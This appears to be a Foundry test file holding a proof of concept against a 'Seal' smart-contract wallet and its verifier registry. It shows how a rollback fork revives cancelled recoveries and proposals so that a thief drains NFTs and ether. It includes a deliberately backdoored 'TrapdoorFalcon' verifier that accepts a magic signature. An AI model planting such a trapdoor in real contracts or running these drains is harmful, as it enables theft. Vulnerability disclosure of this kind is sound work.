// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";

/// Behaves exactly like the "falcon" mock (so it passes the stored known-answer test) but also
/// accepts one magic signature for any key and message.
contract TrapdoorFalcon is IPQVerifier {
    bytes32 constant DOMAIN = keccak256("falcon");
    bytes32 public constant MAGIC = keccak256("trapdoor");

    function verify(bytes calldata pk, bytes calldata m, bytes calldata s) external pure returns (bool) {
        if (s.length == 32 && bytes32(s) == MAGIC) return true;
        return keccak256(s)
            == keccak256(abi.encodePacked(keccak256(abi.encodePacked(DOMAIN, pk, m)), bytes8(0x5151515151515151)));
    }
}

/// PoC: rollback-erases-recovery-cancel
///
/// Seal's RECOVERY_DELAY and the registry's TIMELOCK are measured only with block.timestamp.
/// A "rollback and recover" hard fork (the Q-day emergency plan) puts state and block height
/// back to an earlier block, but post-merge block timestamps are tied to slots, i.e. to wall-clock
/// time, so they do NOT go back. Every cancel made after the rollback point disappears, while a
/// request made before it keeps its readyAt. If the fork lands more than the remaining delay after
/// the rollback point, the request can be finished in the first post-fork block.
///
/// Model: the canonical chain advances both clocks (7200 blocks/day). The fork is
/// vm.revertToState(rollbackPoint) + next block height + current wall-clock timestamp.
contract RollbackErasesRecoveryCancelPoC is Base {
    uint256 constant BLOCKS_PER_DAY = 7200; // 12 s slots

    Seal seal;
    bytes thiefPk = bytes("thief falcon key");
    address thief = makeAddr("thief");

    function setUp() public override {
        super.setUp();
        seal = _aliceSeal();
        _mint(address(seal), 3); // Boys 1..3, sealed
        vm.deal(address(seal), 1 ether);
    }

    // ------------------------------------------------------------ chain model

    /// The canonical chain moves on by `d` days: both clocks advance.
    function _days(uint256 d) internal {
        vm.warp(vm.getBlockTimestamp() + d * 1 days);
        vm.roll(vm.getBlockNumber() + d * BLOCKS_PER_DAY);
    }

    /// Social-consensus fork: state goes back to `snap` (the last kept block is `keptBlock`), the
    /// first new block is keptBlock + 1, and its timestamp is the current slot time.
    function _fork(uint256 snap, uint256 keptBlock, uint256 wallClock) internal {
        vm.revertToState(snap);
        vm.roll(keptBlock + 1);
        vm.warp(wallClock);
    }

    /// The thief holds Alice's stolen SLH-DSA backup key.
    function _thiefStartsRecovery() internal {
        bytes32 digest = seal.recoveryDigest(keccak256(thiefPk), seal.recoveryNonce());
        seal.startRecovery(keccak256(thiefPk), aliceBackupPk, slh.sign(aliceBackupPk, abi.encodePacked(digest)));
    }

    /// Alice does everything right: cancels the recovery AND replaces the stolen backup key.
    function _ownerDefence() internal returns (Seal.Call[] memory calls, uint256 dl, bytes memory sig) {
        calls = new Seal.Call[](2);
        calls[0] = Seal.Call(address(seal), 0, abi.encodeCall(Seal.cancelRecovery, ()));
        calls[1] = Seal.Call(address(seal), 0, abi.encodeCall(Seal.setBackup, (SLH, keccak256("fresh backup"))));
        dl = vm.getBlockTimestamp() + 1 hours;
        sig = _signExec(seal, alicePk, calls, dl, 0);
        vm.prank(relayer);
        seal.execute(calls, dl, 0, alicePk, sig);
        assertEq(seal.pendingKeyHash(), bytes32(0));
        assertEq(seal.backupKeyHash(), keccak256("fresh backup"));
    }

    function _thiefDrains() internal {
        Seal.Call[] memory steal = new Seal.Call[](4);
        for (uint256 i; i < 3; ++i) {
            steal[i] = Seal.Call(address(boys), 0, abi.encodeCall(IERC721.transferFrom, (address(seal), thief, i + 1)));
        }
        steal[3] = Seal.Call(thief, 1 ether, "");
        _exec(seal, thiefPk, steal, 0);
    }

    // ------------------------------------------------------------ control: no fork

    /// Without a fork the defence works: the thief's recovery is dead.
    function test_control_noFork_cancelHolds() public {
        uint256 t0 = vm.getBlockTimestamp();
        _thiefStartsRecovery();
        _days(3);
        _ownerDefence();
        vm.warp(t0 + 12 days);
        vm.roll(vm.getBlockNumber() + 9 * BLOCKS_PER_DAY);
        bytes memory pop = _possession(seal, thiefPk);
        vm.expectRevert(Seal.NoRecovery.selector);
        seal.finishRecovery(thiefPk, pop);
    }

    // ------------------------------------------------------------ (1) the headline

    function test_rollback_erasesCancel_thiefFinishesInFirstBlock() public {
        uint256 t0 = vm.getBlockTimestamp();
        _thiefStartsRecovery(); // day 0, readyAt = day 7
        assertEq(seal.recoveryReadyAt(), t0 + 7 days);

        _days(2); // day 2: large-scale quantum theft begins elsewhere -> this block is kept
        uint256 keptBlock = vm.getBlockNumber();
        uint256 rollbackPoint = vm.snapshotState();

        _days(1); // day 3: Alice cancels AND replaces the stolen backup, well within the 7 days
        (Seal.Call[] memory defence, uint256 dl, bytes memory defenceSig) = _ownerDefence();

        // Day 12: the rollback fork activates. 10 days of blocks are gone; the clock is not.
        _fork(rollbackPoint, keptBlock, t0 + 12 days);
        assertEq(vm.getBlockNumber(), keptBlock + 1, "block height went back");
        assertEq(seal.pendingKeyHash(), keccak256(thiefPk), "the cancel is gone");
        assertEq(seal.backupKeyHash(), keccak256(aliceBackupPk), "the stolen backup is live again");
        assertLe(seal.recoveryReadyAt(), vm.getBlockTimestamp(), "thief's 7 days already elapsed");

        // Alice's signed defence can't be re-posted: its deadline is long gone.
        vm.expectRevert(Seal.Expired.selector);
        seal.execute(defence, dl, 0, alicePk, defenceSig);

        // First post-fork block. The thief's finish is ordered first (builder bribe).
        bytes memory pop = _possession(seal, thiefPk);
        vm.prank(thief);
        seal.finishRecovery(thiefPk, pop);
        assertEq(seal.keyHash(), keccak256(thiefPk));

        // Alice's freshly signed cancel, ordered after it in the same block, dies on WrongKey.
        Seal.Call[] memory cancel = _call(address(seal), 0, abi.encodeCall(Seal.cancelRecovery, ()));
        uint256 dl2 = vm.getBlockTimestamp() + 1 hours;
        bytes memory fresh = _signExec(seal, alicePk, cancel, dl2, 0);
        vm.expectRevert(Seal.WrongKey.selector);
        seal.execute(cancel, dl2, 0, alicePk, fresh);

        _thiefDrains();
        assertEq(boys.ownerOf(1), thief);
        assertEq(boys.ownerOf(2), thief);
        assertEq(boys.ownerOf(3), thief);
        assertEq(thief.balance, 1 ether);
    }

    // ------------------------------------------------------------ (3) the registry, same pattern

    function test_rollback_revivesCancelledVerifierProposal() public {
        // Governor: a Seal (as the README requires) whose Falcon key the attacker also holds.
        bytes memory councilPk = bytes("council falcon key");
        Seal council = _sealFor(councilPk, bytes("council backup"));
        registry.setGovernor(address(council));

        uint256 t0 = vm.getBlockTimestamp();
        TrapdoorFalcon trap = new TrapdoorFalcon();
        VerifierRegistry.KnownAnswer memory none;
        _exec(council, councilPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, address(trap), none))), 0);
        (, uint64 readyAt) = registry.pending(FALCON);
        assertEq(readyAt, t0 + 30 days);

        _days(2);
        uint256 keptBlock = vm.getBlockNumber();
        uint256 rollbackPoint = vm.snapshotState();

        _days(1); // the honest council cancels, well inside the 30 days
        _exec(council, councilPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.cancel, (FALCON))), 0);
        (address next,) = registry.pending(FALCON);
        assertEq(next, address(0));

        // The fork lands 30 days after the rollback point: the proposal is back AND ripe.
        _fork(rollbackPoint, keptBlock, t0 + 32 days);
        address attacker = makeAddr("attacker");
        vm.prank(attacker);
        registry.activate(FALCON); // first post-fork block, anyone
        assertEq(registry.verifierOf(FALCON), address(trap));

        // Any sealed Boy now moves with the magic "signature".
        Seal.Call[] memory steal = _call(address(boys), 0, abi.encodeCall(IERC721.transferFrom, (address(seal), attacker, 1)));
        vm.prank(attacker);
        seal.execute(steal, vm.getBlockTimestamp() + 1, 0, alicePk, abi.encodePacked(trap.MAGIC()));
        assertEq(boys.ownerOf(1), attacker);
    }
}
